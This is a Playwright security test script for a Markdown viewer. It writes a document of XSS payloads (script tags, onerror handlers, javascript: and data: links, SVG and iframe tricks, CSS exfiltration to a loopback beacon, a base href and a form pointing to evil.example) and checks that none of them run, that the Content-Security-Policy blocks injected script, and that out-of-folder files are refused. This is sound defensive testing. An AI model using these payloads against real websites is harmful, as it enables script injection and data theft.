// Copyright 2026 Marcelo Cantos
// SPDX-License-Identifier: Apache-2.0

// Viewer security journey: the shipped binary's view server, a real
// Chrome, real documents on disk. A document the owner did not write must
// not run script in the viewer, by its markup or by the browser's own
// reading of it; the viewer's own scripts (theme, TOC, math, diagrams,
// editor) must keep working under the Content-Security-Policy.
//
//   VELLUM_BINARY=/path/to/vellum node scripts/viewer-security-journey.cjs
//
// Needs Playwright (editor/node_modules, or NODE_PATH) and Google Chrome;
// node with katex and mmdc on PATH for the math and diagram checks. The
// server runs on a free loopback port with HOME in a temporary directory.

const { chromium } = require("playwright");
const fs = require("node:fs");
const http = require("node:http");
const os = require("node:os");
const path = require("node:path");
const { spawn } = require("node:child_process");
const { freePort, isolatedEnv, listenLoopback } = require("./journey-home.cjs");

async function waitFor(fn, what, ms) {
  const deadline = Date.now() + (ms || 10000);
  for (;;) {
    if (await fn()) return;
    if (Date.now() > deadline) throw new Error("timed out waiting for " + what);
    await new Promise((r) => setTimeout(r, 100));
  }
}

const failures = [];
function check(ok, msg) {
  if (!ok) failures.push(msg);
}

// Each payload, if it ever ran, would set window.__pwned (or the parent's),
// call alert, or load the beacon URL.
function payloadDoc(beacon) {
  const hit = (name) => "new Image().src='" + beacon + "/" + name + "';window.__pwned='" + name + "';alert('" + name + "')";
  const lines = [
    "# Payloads",
    "",
    "<script>" + hit("script") + "</script>",
    "",
    "text <script>" + hit("script-inline") + "</script> text",
    "",
    '<img src="missing.png" onerror="' + hit("onerror") + '">',
    "",
    '<body onload="' + hit("body-onload") + '">',
    "",
    '<details open ontoggle="' + hit("ontoggle") + '"><summary>s</summary>x</details>',
    "",
    '<div id="hover" onmouseover="' + hit("onmouseover") + '">hover me</div>',
    "",
    "[js link](javascript:" + hit("js-link") + ")",
    "",
    '<a id="rawjs" href="javascript:' + hit("raw-js-link") + '">raw js link</a>',
    "",
    "[data link](data:text/html;base64,PHNjcmlwdD5wYXJlbnQuX19wd25lZD0xPC9zY3JpcHQ+)",
    "",
    "<svg><script>" + hit("svg-script") + "</script></svg>",
    "",
    '<svg onload="' + hit("svg-onload") + '"></svg>',
    "",
    '<iframe srcdoc="<script>parent.__pwned=1</script>"></iframe>',
    "",
    '<iframe src="javascript:parent.__pwned=1"></iframe>',
    "",
    '<object data="javascript:parent.__pwned=1"></object>',
    "",
    '<embed src="javascript:parent.__pwned=1">',
    "",
    '<meta http-equiv="refresh" content="0;url=javascript:window.__pwned=1">',
    "",
    '<base href="https://evil.example/">',
    "",
    '<form action="https://evil.example/"><button id="formbtn">go</button></form>',
    "",
    '<style>.vellum-toolbar{display:none !important}</style>',
    "",
    '<div style="position:fixed;inset:0;z-index:99999;background:red">overlay</div>',
    "",
    '[title](https://example.com "\\"><script>' + hit("title") + '</script>")',
    "",
    '!["><img src=x onerror=' + hit("alt") + ">](pic.png)",
    "",
    '```"><script>' + hit("fence") + "</script>",
    "x",
    "```",
    "",
    "Footnote[^1].",
    "",
    '[^1]: <img src=x onerror="' + hit("footnote") + '">',
    "",
    "<div>",
    '<img src=x onerror="' + hit("html-block") + '">',
    "</div>",
    "",
    "| cell |",
    "|---|",
    '| <img src=x onerror="' + hit("table") + '"> |',
    "",
    "</body></html><script>" + hit("after-body") + "</script>",
    "",
    "<!-- </body> -->",
    "",
    '<svg><style>@import url("' + beacon + '/import.css"); .vellum-toolbar{display:none!important} .vellum-chrome[data-source^="/"]{background:url("' + beacon + '/exfil")}</style></svg>',
    "",
    '<svg id="overlay" style="position:fixed;inset:0;width:100vw;height:100vh;z-index:99999"></svg>',
    "",
    '<svg data-vellum="consent-always" width="40" height="20"><rect width="40" height="20" fill="red"/></svg>',
    "",
    '<svg><foreignObject width="120" height="24"><a id="pinglink" href="#top" ping="' + beacon + '/ping">ping</a></foreignObject></svg>',
    "",
    '<div id="vellum-consent"></div>',
    '<div id="vellum-editor"></div>',
    "",
    '<svg><use href="sibling.svg#id"></use></svg>',
    "",
    '<svg><a href="https://example.com"><set attributeName="target" to="_top"/><text>top</text></a></svg>',
    "",
    "Tail paragraph.",
    "",
  ];
  return lines.join("\n");
}

function featureDoc() {
  return [
    "# Features",
    "",
    "Inline math $e^{i\\pi} + 1 = 0$ and more.",
    "Fraction $\\frac{1}{2}$.",
    "",
    "```mermaid",
    "%%{initialize: {'theme': 'forest'}}%%",
    "graph TD",
    "  A --> B",
    "```",
    "",
    "## Tasks",
    "",
    "- [ ] first task",
    "- [x] second task",
    "",
    "## Picture",
    "",
    "![pic](pic.png)",
    "",
    "![outside pic](../outside.png)",
    "",
    "[linked page](page.html)",
    "",
    "[outside doc](../outside.md)",
    "",
    "## Drawing",
    "",
      '<svg id="drawing" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 200 60" width="400" onload="window.__pwned=\'svg-onload\'">' +
      '<defs><linearGradient id="grad"><stop offset="0" stop-color="#fff"/></linearGradient></defs>' +
      '<rect class="box" id="drawn-box" width="80" height="30" fill="rgb(10, 20, 30)"/>' +
      '<a xlink:href="https://example.com/svc"><text id="drawn-text" x="10" y="45">Service label</text></a>' +
      '<a id="hijack" href="#x"><set attributeName="href" to="javascript:window.__pwned=\'svg-set\'"/><text x="100" y="45">x</text></a>' +
      '<foreignObject x="100" y="0" width="100" height="30"><div xmlns="http://www.w3.org/1999/xhtml" id="drawn-label">wrapped label<img src="x" onerror="window.__pwned=\'svg-fo\'"></div></foreignObject>' +
      "<script>window.__pwned='svg-script'</script>" +
      "</svg>",
    "",
  ].join("\n");
}

// A 1x1 PNG.
const PNG = Buffer.from(
  "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==",
  "base64"
);

(async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "vellum-security-journey-"));
  const root = fs.realpathSync(dir);
  const docs = path.join(root, "docs");
  fs.mkdirSync(docs);
  const beaconHits = [];
  const beacon = http.createServer((req, res) => {
    beaconHits.push(req.url);
    res.end();
  });
  const beaconPort = await listenLoopback(beacon);
  const beaconURL = "http://127.0.0.1:" + beaconPort + "/hit";

  const payloads = path.join(docs, "payloads.md");
  const features = path.join(docs, "features.md");
  fs.writeFileSync(payloads, payloadDoc(beaconURL));
  fs.writeFileSync(features, featureDoc());
  fs.writeFileSync(path.join(docs, "pic.png"), PNG);
  const tasks = path.join(docs, "tasks.md");
  const tasksSrc = "# Tasks\n\n```\n- [ ] example in code\n```\n\n> - [ ] quoted task\n\n- [ ] real task <input type=checkbox aria-label=example>\n\n- [ ] loose one\n\n- [ ] loose two\n";
  fs.writeFileSync(tasks, tasksSrc);
  fs.writeFileSync(path.join(root, "outside.png"), PNG);
  fs.writeFileSync(path.join(root, "outside.md"), "# Outside\n\nSECRET-OUTSIDE\n");
  fs.writeFileSync(path.join(docs, "page.html"), "<!doctype html><title>linked</title><p id=linked>linked page</p><script>window.__ran=1;try{parent.__pwned='linked-html'}catch(e){}</script>");

  const port = await freePort();
  const origin = "http://127.0.0.1:" + port;
  const home = path.join(root, "home");
  fs.mkdirSync(home);
  const server = spawn(process.env.VELLUM_BINARY || "./vellum", ["serve-view", "--addr", "127.0.0.1:" + port], {
    stdio: "inherit",
    env: isolatedEnv({
      HOME: home,
      XDG_CONFIG_HOME: path.join(home, ".config"),
      VELLUM_VIEW_ADDR: "",
    }),
  });
  const browser = await chromium.launch({ headless: true, channel: "chrome" });
  let server2 = null;
  try {
    await waitFor(async () => {
      try {
        return (await fetch(origin + "/healthz")).ok;
      } catch (e) {
        return false;
      }
    }, "server health");

    const context = await browser.newContext({ viewport: { width: 1200, height: 900 } });
    const page = await context.newPage();
    page.setDefaultTimeout(15000);
    const dialogs = [];
    const errors = [];
    const cspViolations = [];
    page.on("dialog", (d) => {
      dialogs.push(d.message());
      d.dismiss().catch(() => {});
    });
    page.on("pageerror", (e) => errors.push(String(e)));
    page.on("console", (m) => {
      if (/Content Security Policy|Refused to/i.test(m.text())) cspViolations.push(m.text());
    });

    // 1. A document full of payloads: nothing runs, the viewer still does.
    await page.goto(origin + payloads);
    await page.waitForSelector(".vellum-article h1");
    await page.waitForFunction(() => document.querySelectorAll("#vellum-toc-nav a").length > 0);
    // Give image errors, toggles and refreshes time to fire, then provoke
    // the handlers a reader would trigger.
    await page.evaluate(() => {
      const art = document.querySelector(".vellum-article");
      for (const el of art.querySelectorAll("*")) {
        // Not click: a click on a figure opens the viewer's lightbox.
        for (const type of ["mouseover", "mouseenter", "focus", "toggle"]) {
          try {
            el.dispatchEvent(new Event(type, { bubbles: true }));
          } catch (e) {}
        }
      }
    });
    await page.waitForTimeout(800);
    const state = await page.evaluate(() => ({
      pwned: window.__pwned || null,
      jsLinks: Array.from(document.querySelectorAll("a[href]")).filter((a) => /^\s*(javascript|data|vbscript):/i.test(a.getAttribute("href"))).length,
      toolbarVisible: getComputedStyle(document.querySelector(".vellum-toolbar")).display !== "none",
      overlay: Array.from(document.querySelectorAll(".vellum-article div, .vellum-article svg")).some((d) => getComputedStyle(d).position === "fixed"),
      forged: document.querySelector('.vellum-article [data-vellum], .vellum-article [ping], .vellum-article use[href*="sibling"]') !== null,
      consentIsChrome: document.getElementById("vellum-consent")?.getAttribute("role") === "dialog",
      liveChromeScript: Array.from(document.scripts).some((s) => s.nonce && s.textContent.includes("buildTOC")),
      iframes: document.querySelectorAll(".vellum-article iframe, .vellum-article object, .vellum-article embed").length,
      base: document.baseURI,
      tail: document.body.textContent.includes("Tail paragraph."),
      chromeScriptRan: Boolean(document.documentElement.dataset.vellumTheme),
      url: location.href,
    }));
    check(state.pwned === null, "a payload ran: " + state.pwned);
    check(state.jsLinks === 0, state.jsLinks + " script-URL links survived");
    check(state.toolbarVisible, "a document style hid the viewer toolbar");
    check(!state.overlay, "a document element is position:fixed over the viewer");
    check(!state.forged, "a document forged a viewer control, ping or external use");
    check(state.consentIsChrome, "a document id shadowed the consent dialog");
    check(state.liveChromeScript, "the chrome script is not a live element");
    check(state.iframes === 0, "embedded frames survived");
    check(state.base.startsWith(origin + "/"), "document changed the base URL to " + state.base);
    check(state.tail, "content after the payloads was lost");
    check(state.chromeScriptRan, "the viewer's theme script did not run");
    check(state.url === origin + payloads, "page navigated away to " + state.url);
    // Clicking what is left of the script links does nothing.
    await page.evaluate(() => document.getElementById("rawjs").click());
    await page.waitForTimeout(200);
    check((await page.evaluate(() => window.__pwned || null)) === null, "raw javascript: link ran on click");

    // 2. The second layer: the policy alone refuses injected script.
    const before = cspViolations.length;
    await page.evaluate(() => {
      const s = document.createElement("script");
      s.textContent = "window.__cspBypass = 'inline'";
      document.body.appendChild(s);
      const d = document.createElement("div");
      d.innerHTML = '<img src="nope.png" onerror="window.__cspBypass = \'handler\'">';
      document.body.appendChild(d);
      const ext = document.createElement("script");
      ext.src = "pic.png.js";
      document.body.appendChild(ext);
      const a = document.createElement("a");
      a.href = "javascript:window.__cspBypass='url'";
      document.body.appendChild(a);
      a.click();
    });
    await page.waitForTimeout(500);
    check((await page.evaluate(() => window.__cspBypass || null)) === null, "CSP let injected script run");
    check(cspViolations.length > before, "CSP reported no refusal for injected script (is the policy sent?)");

    // 3. The viewer's own features under the policy.
    const ownViolations = cspViolations.length;
    await page.goto(origin + features);
    await page.waitForSelector(".vellum-article h1");
    await page.waitForFunction(() => document.querySelector(".vellum-article .katex"), null, { timeout: 30000 });
    const fraction = page.locator(".vellum-article .katex .mfrac").first();
    const [numeratorTop, denominatorTop] = await fraction.evaluate((node) =>
      ["1", "2"].map((digit) => Array.from(node.querySelectorAll(".mord"))
        .find((span) => span.childElementCount === 0 && span.textContent === digit)
        .getBoundingClientRect().top));
    check(numeratorTop < denominatorTop, "KaTeX did not lay out the numerator above the denominator");
    await page.waitForFunction(() => document.querySelector(".vellum-article .mermaid-svg svg"), null, { timeout: 60000 });
    const forestNode = page.locator(".vellum-article .mermaid-svg svg .node rect").first();
    check(await forestNode.evaluate((node) => getComputedStyle(node).fill) === "rgb(205, 228, 152)",
      "the rendered diagram lost its forest node fill");
    const theme0 = await page.evaluate(() => document.documentElement.dataset.vellumTheme);
    await page.click('[data-vellum="theme"]');
    const theme1 = await page.evaluate(() => document.documentElement.dataset.vellumTheme);
    check(theme0 !== theme1, "theme button did nothing");
    await page.waitForFunction(() => {
      const img = document.querySelector('.vellum-article img[alt="pic"]');
      return img && img.complete && img.naturalWidth === 1;
    });
    // Editor: opens, edits, saves to disk.
    await page.click('[data-vellum="edit"]');
    await page.waitForSelector(".cm-content");
    await page.click(".cm-content");
    await page.keyboard.press(process.platform === "darwin" ? "Meta+End" : "Control+End");
    await page.keyboard.type("\nEdited in the journey.\n");
    await page.keyboard.press(process.platform === "darwin" ? "Meta+s" : "Control+s");
    await waitFor(() => fs.readFileSync(features, "utf8").includes("Edited in the journey."), "editor save");
    await page.click('[data-vellum="ed-close"]');
    check(cspViolations.length === ownViolations, "the viewer's own features hit the CSP: " + cspViolations.slice(ownViolations).join(" | "));

    // 4. Only docs/ is served: the browser's own requests for a file
    // outside it (an image, a followed link) are refused; the user can
    // still open that file directly, which serves its folder.
    await page.goto(origin + features);
    await page.waitForSelector(".vellum-article h1");
    await page.waitForTimeout(300);
    const outsidePic = await page.evaluate(() => {
      const img = document.querySelector('.vellum-article img[alt="outside pic"]');
      return img ? { complete: img.complete, w: img.naturalWidth } : null;
    });
    check(outsidePic && outsidePic.w === 0, "an image outside the served folder loaded: " + JSON.stringify(outsidePic));
    const [outResp] = await Promise.all([page.waitForNavigation(), page.click('a[href$="outside.md"]')]);
    check(outResp && outResp.status() === 403, "a link out of the served folder was served: " + (outResp && outResp.status()));
    check(!(await page.content()).includes("SECRET-OUTSIDE"), "outside document content shown after a link");
    const direct = await page.goto(origin + path.join(root, "outside.md"));
    check(direct.status() === 200, "opening the outside document directly: " + direct.status());

    // 5. A linked HTML page opens sandboxed: no script, opaque origin.
    await page.goto(origin + features);
    await page.waitForSelector(".vellum-article h1");
    await Promise.all([page.waitForNavigation(), page.click('a[href$="page.html"]')]);
    await page.waitForSelector("#linked");
    const linked = await page.evaluate(() => ({ ran: window.__ran || null, origin: window.origin }));
    check(linked.ran === null, "a linked HTML file ran its script");
    check(linked.origin === "null", "a linked HTML file runs in the viewer's origin: " + linked.origin);

    // 6. Task checkboxes edit exactly the task clicked, and a click on a
    // page whose file has changed underneath it is refused. Delay the
    // real watch stamp so the page cannot reload before the clicks.
    const tasksPage = await context.newPage();
    tasksPage.setDefaultTimeout(15000);
    tasksPage.on("pageerror", (e) => errors.push(String(e)));
    let taskWatch;
    let watchedStamp;
    await tasksPage.routeWebSocket(/\/_vellum\/watch/, (socket) => {
      taskWatch = socket;
      socket.connectToServer().onMessage((message) => {
        watchedStamp = String(message);
      });
    });
    await tasksPage.goto(origin + tasks);
    await tasksPage.waitForSelector(".vellum-article li[data-task-index]");
    const boxes = await tasksPage.evaluate(() =>
      Array.from(document.querySelectorAll(".vellum-article input[type=checkbox][data-task-index]")).map((b) => ({
        text: b.closest("li").textContent.trim(),
        enabled: !b.disabled,
        line: b.closest("li").getAttribute("data-task-line"),
      }))
    );
    check(
      JSON.stringify(boxes.map((b) => b.text)) === JSON.stringify(["quoted task", "real task", "loose one", "loose two"]),
      "page checkboxes: " + JSON.stringify(boxes)
    );
    check(boxes.every((b) => b.enabled), "a task checkbox is disabled: " + JSON.stringify(boxes));
    const box = (text) => tasksPage.locator(".vellum-article li", { hasText: text }).locator("input[type=checkbox][data-task-index]");
    await box("quoted task").click();
    await tasksPage.click('[data-vellum="consent-session"]');
    await waitFor(() => fs.readFileSync(tasks, "utf8").includes("> - [x] quoted task"), "quoted task ticked on disk");
    let onDisk = fs.readFileSync(tasks, "utf8");
    check(onDisk === tasksSrc.replace("> - [ ] quoted", "> - [x] quoted"), "the toggle changed more than the quoted task:\n" + onDisk);
    const rawBox = tasksPage.getByRole("checkbox", { name: "example", exact: true });
    check((await rawBox.getAttribute("data-task-index")) === null, "raw HTML checkbox was assigned a task identity");
    await rawBox.click();
    // Two quick clicks: both land, one after the other.
    await box("loose one").click();
    await box("loose two").click();
    await waitFor(() => /- \[x\] loose one[\s\S]*- \[x\] loose two/.test(fs.readFileSync(tasks, "utf8")), "both loose tasks ticked");
    check(fs.readFileSync(tasks, "utf8").includes("- [ ] real task"), "raw HTML checkbox changed its enclosing task");
    // Someone edits the file; this page still shows the old version.
    const edited = "- [ ] inserted above\n\n" + fs.readFileSync(tasks, "utf8");
    fs.writeFileSync(tasks, edited);
    await waitFor(
      () => watchedStamp?.trim().endsWith(" " + Buffer.byteLength(edited)),
      "real watch stamp for the outside edit"
    );
    const refusals = [];
    tasksPage.on("response", (response) => {
      if (response.url().includes("/_vellum/task-toggle")) refusals.push(response);
    });
    // Both changes go through the real page's click handler before the
    // first finishes. Both are refused, leaving the original check state.
    await box("real task").evaluate((input) => {
      input.click();
      input.click();
    });
    await waitFor(() => refusals.length === 2, "both stale toggle responses");
    await Promise.all(refusals.map((response) => response.finished()));
    check(refusals.every((response) => response.status() === 409), "a stale toggle was not refused");
    const status = tasksPage.locator("#vellum-status");
    await status.waitFor({ state: "visible" });
    check(fs.readFileSync(tasks, "utf8") === edited, "a click on a stale page wrote the file:\n" + fs.readFileSync(tasks, "utf8"));
    check(!(await box("real task").isChecked()), "the refused checkbox stayed ticked");
    check(/changed on disk/.test(await status.textContent()), "no reason for the refused toggle");
    taskWatch.send(watchedStamp);
    await tasksPage.getByText("inserted above", { exact: true }).waitFor();
    check(await status.isVisible() && /changed on disk/.test(await status.textContent()), "the watch reload hid the refusal reason");
    await tasksPage.close();

    check(dialogs.length === 0, "dialogs opened: " + dialogs.join(", "));
    check(beaconHits.length === 0, "beacon hit: " + beaconHits.join(", "));
    check(errors.length === 0, "page errors: " + errors.join(" | "));

    // 6b. A drawing written inline stays real SVG: its shapes, styles,
    // text and labels draw, and nothing in it runs (🎯T83).
    await page.goto(origin + features);
    await page.waitForSelector(".vellum-article h1");
    const drawing = await page.evaluate(() => {
      const svg = document.querySelector(".vellum-article svg#drawing");
      if (!svg) return null;
      const box = document.getElementById("drawn-box");
      const text = document.getElementById("drawn-text");
      const label = document.getElementById("drawn-label");
      const r = svg.getBoundingClientRect();
      return {
        ns: svg.namespaceURI,
        width: Math.round(r.width),
        boxFill: box && getComputedStyle(box).fill,
        textWidth: text ? Math.round(text.getBBox().width) : 0,
        textLink: text && text.parentNode.getAttribute("xlink:href"),
        labelHeight: label ? Math.round(label.getBoundingClientRect().height) : 0,
        // What a click follows: the animated value, after any <set>.
        hijack: document.getElementById("hijack") && document.getElementById("hijack").href.animVal,
      };
    });
    check(drawing !== null, "the inline SVG is missing from the page");
    if (drawing) {
      check(drawing.ns === "http://www.w3.org/2000/svg", "the inline drawing is not SVG: " + drawing.ns);
      check(drawing.width === 400, "the inline SVG is " + drawing.width + "px wide, want 400");
      check(drawing.boxFill === "rgb(10, 20, 30)", "the drawing's fill did not apply: " + drawing.boxFill);
      check(drawing.textWidth > 20, "the drawing's text did not lay out: " + drawing.textWidth);
      check(drawing.textLink === "https://example.com/svc", "the drawing's link was lost: " + drawing.textLink);
      check(drawing.labelHeight > 0, "the foreignObject label did not lay out");
      check(!/^\s*javascript:/i.test(drawing.hijack || ""), "an animation turned the link into script: " + drawing.hijack);
    }
    await page.waitForTimeout(500);
    check((await page.evaluate(() => window.__pwned || null)) === null, "a payload in the inline SVG ran: " + (await page.evaluate(() => window.__pwned || null)));

    // 7. The owner's opt-out. A second server whose config.yaml lists "/"
    // under viewer.folders serves a page's own requests with no open
    // first: the same image and link that section 4 saw refused.
    const home2 = path.join(root, "home2");
    fs.mkdirSync(path.join(home2, ".config", "vellum"), { recursive: true });
    fs.writeFileSync(path.join(home2, ".config", "vellum", "config.yaml"), "viewer:\n  folders:\n    - /\n");
    const port2 = await freePort();
    const origin2 = "http://127.0.0.1:" + port2;
    server2 = spawn(process.env.VELLUM_BINARY || "./vellum", ["serve-view", "--addr", "127.0.0.1:" + port2], {
      stdio: "inherit",
      env: isolatedEnv({
        HOME: home2,
        XDG_CONFIG_HOME: path.join(home2, ".config"),
        VELLUM_VIEW_ADDR: "",
      }),
    });
    await waitFor(async () => {
      try {
        return (await fetch(origin2 + "/healthz")).ok;
      } catch (e) {
        return false;
      }
    }, "second server health");
    const open = await context.newPage();
    open.setDefaultTimeout(15000);
    await open.goto(origin2 + features);
    await open.waitForSelector(".vellum-article h1");
    await open.waitForFunction(() => {
      const img = document.querySelector('.vellum-article img[alt="outside pic"]');
      return img && img.complete;
    });
    const servedPic = await open.evaluate(() => document.querySelector('.vellum-article img[alt="outside pic"]').naturalWidth);
    check(servedPic > 0, "with viewer.folders, an image in a listed folder did not load");
    const [servedResp] = await Promise.all([open.waitForNavigation(), open.click('a[href$="outside.md"]')]);
    check(servedResp && servedResp.status() === 200, "with viewer.folders, a link into a listed folder: " + (servedResp && servedResp.status()));
    check((await open.content()).includes("SECRET-OUTSIDE"), "with viewer.folders, the linked document is not shown");
    const reloaded = await open.reload();
    check(reloaded && reloaded.status() === 200, "with viewer.folders, reloading a tab reached by a link: " + (reloaded && reloaded.status()));
    await open.close();
  } finally {
    await browser.close();
    server.kill();
    if (server2) server2.kill();
    beacon.close();
    fs.rmSync(dir, { recursive: true, force: true });
  }
  if (failures.length) {
    for (const f of failures) console.error("FAIL: " + f);
    process.exitCode = 1;
    return;
  }
  console.log("PASS: payloads inert, CSP refuses injected script, viewer features work, only opened folders served, linked HTML sandboxed, task toggles exact and refused when stale, viewer.folders serves a listed folder with no open, inline SVG drawn as SVG with nothing in it run");
})().catch((e) => {
  console.error(e);
  process.exitCode = 1;
});
